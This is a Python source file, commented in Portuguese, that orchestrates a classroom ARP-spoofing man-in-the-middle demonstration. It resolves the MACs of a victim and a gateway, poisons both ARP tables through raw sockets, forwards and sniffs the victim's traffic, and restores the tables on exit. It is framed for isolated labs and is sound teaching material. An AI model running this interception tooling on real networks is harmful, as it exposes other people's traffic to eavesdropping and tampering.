"""Orquestrador da demonstração ARP/MITM.

Uso didático em laboratório isolado. Não usar em redes de terceiros.
"""

from __future__ import annotations

import argparse
import ipaddress
import signal
import socket
import threading

import arp
import mitm
import netutils

PREFIX_LEN = 16


def positive_int(value: str) -> int:
    try:
        number = int(value)
    except ValueError as exc:
        raise argparse.ArgumentTypeError("número inteiro esperado") from exc
    if number <= 0:
        raise argparse.ArgumentTypeError("o valor deve ser maior que zero")
    return number


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Demonstração didática de ARP spoofing/MITM com raw sockets.",
        epilog=(
            "USE APENAS EM LABORATÓRIO PRÓPRIO E ISOLADO. "
            "Ao final, as tabelas ARP são restauradas automaticamente."
        ),
    )
    parser.add_argument("-i", "--iface", help="interface (default: detectada via /proc/net/route)")
    parser.add_argument("-t", "--target", required=True, help="IPv4 da vítima")
    parser.add_argument("-g", "--gateway", help="IPv4 do gateway (default: /proc/net/route)")
    parser.add_argument(
        "--dry-run", action="store_true",
        help="apenas envenena e mostra as tabelas, sem encaminhar tráfego",
    )
    parser.add_argument(
        "--duration", type=positive_int,
        help="termina automaticamente após N segundos (default: até Ctrl+C)",
    )
    parser.add_argument("--yes", action="store_true", help="pula a confirmação interativa")
    return parser


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    return build_parser().parse_args(argv)


def validate_addresses(target: str, gateway: str, local_ip: str, prefix: int = PREFIX_LEN) -> None:
    """Valida IPs e garante que vítima, gateway e atacante estão na mesma rede."""
    ipaddress.ip_address(target)
    ipaddress.ip_address(gateway)
    ipaddress.ip_address(local_ip)
    if target == gateway:
        raise ValueError("a vítima e o gateway não podem ter o mesmo IP")
    if not netutils.same_subnet(target, gateway, prefix):
        raise ValueError(f"vítima {target} e gateway {gateway} estão em redes diferentes")
    if not netutils.same_subnet(local_ip, gateway, prefix):
        raise ValueError(f"atacante {local_ip} e gateway {gateway} estão em redes diferentes")


def print_arp_table(label: str, only_ips: set[str] | None = None) -> None:
    """Imprime a tabela ARP local (útil para registrar no trabalho)."""
    print(f"\n--- Tabela ARP do atacante ({label}) ---")
    try:
        rows = netutils.read_arp_table()
    except OSError as exc:
        print(f"  (não foi possível ler /proc/net/arp: {exc})")
        return
    if only_ips is not None:
        rows = [row for row in rows if row["ip"] in only_ips]
    if not rows:
        print("  (nenhuma entrada)")
        return
    for row in rows:
        print(f"  {row['ip']:<15} -> {row['mac']}  dev {row['iface']}")


def make_signal_handler(stop_event: threading.Event):
    def handler(_signum, _frame) -> None:
        stop_event.set()

    return handler


def confirm(args: argparse.Namespace, iface: str, attacker_ip: str, target: str, gateway: str) -> bool:
    if args.yes:
        return True
    print("\n=== DEMONSTRAÇÃO ARP MITM (uso exclusivo em lab isolado) ===")
    print(f"iface={iface}  atacante={attacker_ip}  vítima={target}  gateway={gateway}")
    print(f"Vítima {target} e gateway {gateway} terão suas tabelas alteradas.")
    return input("Digite 's' para continuar [s/N]: ").strip().lower() in {"s", "sim", "y", "yes"}


def run(args: argparse.Namespace) -> int:
    route_iface, route_gateway = netutils.get_gateway_and_interface()
    iface = args.iface or route_iface
    gateway = args.gateway or route_gateway

    local_ip = netutils.get_local_ip(iface)
    local_mac = netutils.get_mac(iface)
    validate_addresses(args.target, gateway, local_ip)

    arp_sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(arp.ETH_P_ARP))
    arp_sock.bind((iface, 0))
    capture_sock = None

    try:
        print(f"Resolvendo MACs em {iface} ...")
        victim_mac = netutils.resolve_mac(arp_sock, args.target, local_mac, local_ip)
        gateway_mac = netutils.resolve_mac(arp_sock, gateway, local_mac, local_ip)
        print(f"  vítima : {args.target} -> {victim_mac}")
        print(f"  gateway: {gateway} -> {gateway_mac}")
        print_arp_table("MACs reais, antes do ataque", only_ips={args.target, gateway})

        if not confirm(args, iface, local_ip, args.target, gateway):
            print("Cancelado pelo usuário.")
            return 1

        capture_sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(arp.ETH_P_ALL))
        capture_sock.bind((iface, 0))

        stop_event = threading.Event()
        signal.signal(signal.SIGINT, make_signal_handler(stop_event))
        signal.signal(signal.SIGTERM, make_signal_handler(stop_event))

        spoofer = mitm.ArpSpoofer(
            arp_sock,
            attacker_mac=local_mac,
            attacker_ip=local_ip,
            victim_ip=args.target,
            victim_mac=victim_mac,
            gateway_ip=gateway,
            gateway_mac=gateway_mac,
        )
        sniffer = mitm.Sniffer()
        forwarder = mitm.Forwarder(
            capture_sock,
            attacker_mac=local_mac,
            victim_mac=victim_mac,
            gateway_mac=gateway_mac,
        )

        threads = [threading.Thread(target=spoofer.run, args=(stop_event,), daemon=True)]
        if not args.dry_run:
            threads.append(
                threading.Thread(
                    target=mitm.capture_loop,
                    args=(capture_sock, forwarder, sniffer, stop_event),
                    daemon=True,
                )
            )

        print("\nAtacante no meio. Ctrl+C para restaurar.\n")
        for thread in threads:
            thread.start()

        try:
            if args.duration:
                stop_event.wait(args.duration)
                stop_event.set()
            else:
                while not stop_event.is_set():
                    stop_event.wait(2)
                    print(f"  captura: {sniffer.summary()}", flush=True)
        finally:
            stop_event.set()
            print("\nRestaurando tabelas ARP ...")
            spoofer.restore()
            for thread in threads:
                thread.join(timeout=2)
            print(f"Final: {sniffer.summary()}")
    finally:
        arp_sock.close()
        if capture_sock is not None:
            capture_sock.close()

    return 0


def main() -> int:
    try:
        return run(parse_args())
    except (netutils.NetworkError, ValueError, OSError) as exc:
        print(f"Erro: {exc}")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
